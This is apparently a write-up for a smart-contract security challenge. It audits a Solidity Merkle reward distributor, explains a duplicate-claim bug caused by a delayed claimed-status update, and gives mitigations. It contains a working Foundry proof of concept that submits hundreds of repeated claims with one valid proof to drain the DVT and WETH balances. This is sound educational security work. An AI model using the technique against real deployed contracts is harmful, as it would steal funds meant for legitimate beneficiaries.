 # The Rewarder – Security Audit Report

## 1. Vulnerability Title
**Duplicate Reward Claims Due to Delayed Claimed-Status Updates**

**Severity:** High

**Affected Contract:** `TheRewarderDistributor.sol`

**Affected Function:** `claimRewards()`

## 2. Vulnerability Description
```javascript

if (token != inputTokens[inputClaim.tokenIndex]) {
    if (address(token) != address(0)) {
        if (!_setClaimed(token, amount, wordPosition, bitsSet))
            revert AlreadyClaimed();
    }

    token = inputTokens[inputClaim.tokenIndex];
    bitsSet = 1 << bitPosition;
    amount = inputClaim.amount;
} else {
    bitsSet = bitsSet | (1 << bitPosition);
    amount += inputClaim.amount;
}

 ```

The `claimRewards()` function allows users to submit multiple reward claims in a single transaction.

During the claim-processing loop, the contract verifies each Merkle proof and transfers the corresponding reward tokens. However, the claimed-status bitmap is not updated immediately for each claim.

Instead, the contract accumulates the claim amount and bitmap bits, and updates the claimed status later through `_setClaimed()`.

As a result, multiple identical claims can pass the verification process within the same transaction because the claimed-status bitmap has not yet been updated in storage.

This allows an attacker to claim the same reward allocation multiple times.

## 3. Root Cause

The root cause is the delayed update of the claimed-status bitmap.

The function processes reward transfers before calling `_setClaimed()` to record the claimed status.

Consequently, repeated claims for the same batch can be processed before the contract checks and updates the corresponding claimed-status bit.

## 4. Impact

An attacker can exploit this behavior to claim the same reward allocation multiple times within a single transaction.

This can result in:

- Unauthorized reward token transfers.
- Multiple claims using a single valid Merkle proof.
- Depletion of the distributor's DVT and WETH balances.
- Loss of funds intended for legitimate beneficiaries.

## 5. Proof of Concept (Foundry)

The vulnerability was reproduced using a Foundry test.

The test submits repeated claims using the same beneficiary, allocation amount, and valid Merkle proof within a single transaction.

**Test file:** `test/TheRewarder.t.sol`

**Test function:** `test_theRewarder()`

### PoC Code

```javascript

function test_theRewarder() public {
    // 1. Initial balances
    uint256[4] memory beforeBalances;

    beforeBalances[0] = dvt.balanceOf(address(distributor));
    beforeBalances[1] = weth.balanceOf(address(distributor));
    beforeBalances[2] = dvt.balanceOf(recovery);
    beforeBalances[3] = weth.balanceOf(recovery);

    console.log("DVT balance before:", beforeBalances[0]);
    console.log("WETH balance before:", beforeBalances[1]);

    console.log("DVT remaining before:", distributor.getRemaining(address(dvt)));
    console.log("WETH remaining before:", distributor.getRemaining(address(weth)));

    console.log("Recovery DVT before:", beforeBalances[2]);
    console.log("Recovery WETH before:", beforeBalances[3]);

    {
        uint256 dvtClaimCount = 867;
        uint256 wethClaimCount = 853;

        uint256 dvtClaimAmount = 11524763827831882;
        uint256 wethClaimAmount = 1171088749244340;

        // Load Merkle leaves
        bytes32[] memory dvtLeaves =
            _loadRewards("/test/the-rewarder/dvt-distribution.json");

        bytes32[] memory wethLeaves =
            _loadRewards("/test/the-rewarder/weth-distribution.json");

        // Generate proofs for beneficiary index 188
        bytes32[] memory dvtProof = merkle.getProof(dvtLeaves, 188);
        bytes32[] memory wethProof = merkle.getProof(wethLeaves, 188);

        // Set tokens
        IERC20[] memory tokensToClaim = new IERC20[](2);
        tokensToClaim[0] = IERC20(address(dvt));
        tokensToClaim[1] = IERC20(address(weth));

        // Create claims array
        Claim[] memory inputClaims =
            new Claim[](dvtClaimCount + wethClaimCount);

        // Add DVT claims
        for (uint256 i = 0; i < dvtClaimCount; i++) {
            inputClaims[i] = Claim({
                batchNumber: 0,
                amount: dvtClaimAmount,
                tokenIndex: 0,
                proof: dvtProof
            });
        }

        // Add WETH claims
        for (uint256 i = 0; i < wethClaimCount; i++) {
            inputClaims[dvtClaimCount + i] = Claim({
                batchNumber: 0,
                amount: wethClaimAmount,
                tokenIndex: 1,
                proof: wethProof
            });
        }

        // 3. Execute exploit as beneficiary
        address attacker = 0x44E97aF4418b7a17AABD8090bEA0A471a366305C;

        vm.startPrank(attacker, attacker);

        distributor.claimRewards({
            inputClaims: inputClaims,
            inputTokens: tokensToClaim
        });

        // Transfer claimed tokens to recovery
        dvt.transfer(recovery, dvt.balanceOf(attacker));
        weth.transfer(recovery, weth.balanceOf(attacker));

        vm.stopPrank();
    }

    // 4. Check balances after exploit
    uint256[2] memory afterBalances;

    afterBalances[0] = dvt.balanceOf(address(distributor));
    afterBalances[1] = weth.balanceOf(address(distributor));

    console.log("DVT balance after:", afterBalances[0]);
    console.log("WETH balance after:", afterBalances[1]);

    console.log("Recovery DVT after:", dvt.balanceOf(recovery));
    console.log("Recovery WETH after:", weth.balanceOf(recovery));

    // 5. Verify remaining distributor balances
    assertEq(afterBalances[0], 5527736881763497);
    assertEq(afterBalances[1], 832913906449755);

    // Verify actual balances against internal remaining amounts
    assertEq(afterBalances[0], distributor.getRemaining(address(dvt)));
    assertEq(afterBalances[1], distributor.getRemaining(address(weth)));

    // 6. Verify recovery received all drained tokens
    assertEq(
        dvt.balanceOf(recovery),
        beforeBalances[2] + beforeBalances[0] - afterBalances[0]
    );

    assertEq(
        weth.balanceOf(recovery),
        beforeBalances[3] + beforeBalances[1] - afterBalances[1]
    );

    // 7. Original challenge success checks
    _isSolved();
   }

```

## 6. Recommended Mitigation

The contract should update the claimed-status bitmap before performing reward token transfers.

Recommended measures:

1. Validate all claims before executing transfers.
2. Prevent duplicate batch claims within the same transaction.
3. Update claimed-status storage before external token transfers.
4. Follow the Checks-Effects-Interactions pattern.

These changes prevent repeated claims from being processed using an outdated claimed-status bitmap.

## 7. Conclusion

The Rewarder challenge demonstrates how delayed state updates in a reward-claiming mechanism can lead to duplicate claims and unauthorized token transfers.

A valid Merkle proof alone is not sufficient to prevent repeated claims if the claimed status is not updated at the correct time.

The vulnerability was successfully investigated, reproduced using a Foundry PoC, and verified by completing the challenge.